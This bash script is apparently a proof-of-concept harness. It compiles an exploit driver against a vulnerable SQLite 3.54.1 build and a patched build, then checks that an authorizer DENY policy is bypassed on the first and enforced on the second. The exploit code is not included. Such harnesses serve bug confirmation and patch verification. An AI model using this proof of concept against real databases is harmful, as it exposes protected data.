#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"

ZIG="/home/millie/tools/toolchain/zig-linux-x86_64-0.14.0/zig"
[ -x "$ZIG" ] || { echo "zig not at $ZIG" >&2; exit 2; }

mkdir -p build

# vendor/sqlite3-vuln.c  = unmodified SQLite 3.54.1 amalgamation (latest release)
# vendor/sqlite3-fixed.c = same amalgamation + the 4-line b95bb0a82c50 fix
#                          (src/resolve.c lookupName FULL JOIN USING loop)
if [ ! -x build/poc_vuln ]; then
    echo "[*] Compiling driver against sqlite3-vuln.c (3.54.1, vulnerable)"
    "$ZIG" cc -std=gnu11 -O1 -w -Ivendor build/exploit.c vendor/sqlite3-vuln.c \
        -o build/poc_vuln
fi
if [ ! -x build/poc_fixed ]; then
    echo "[*] Compiling driver against sqlite3-fixed.c (3.54.1 + b95bb0a82c50)"
    "$ZIG" cc -std=gnu11 -O1 -w -Ivendor build/exploit.c vendor/sqlite3-fixed.c \
        -o build/poc_fixed
fi

echo
echo "=== vulnerable — SQLite 3.54.1 (latest release) ==="
set +e
vuln_out=$(./build/poc_vuln 2>&1)
vuln_rc=$?
echo "$vuln_out"

echo
echo "=== fixed — SQLite 3.54.1 + b95bb0a82c50 ==="
fixed_out=$(./build/poc_fixed 2>&1)
fixed_rc=$?
echo "$fixed_out"
set -e

echo
echo "=== RESULT ==="
if [ $vuln_rc -eq 0 ] \
   && echo "$vuln_out" | grep -q "SQL-PICKLOCK-AUTH-BYPASS-CONFIRMED" \
   && [ $fixed_rc -ne 0 ] \
   && echo "$fixed_out" | grep -q "SQL-PICKLOCK-BYPASS-BLOCKED"; then
    echo "[+] 3.54.1 leaked the protected column despite the DENY policy"
    echo "[+] fixed build rejected the same query with 'access to secrets.x is prohibited'"
    echo "SQL-PICKLOCK-AUTH-BYPASS-CONFIRMED"
    exit 0
fi

echo "[!] Unexpected differential (vuln rc=$vuln_rc, fixed rc=$fixed_rc)"
exit 1
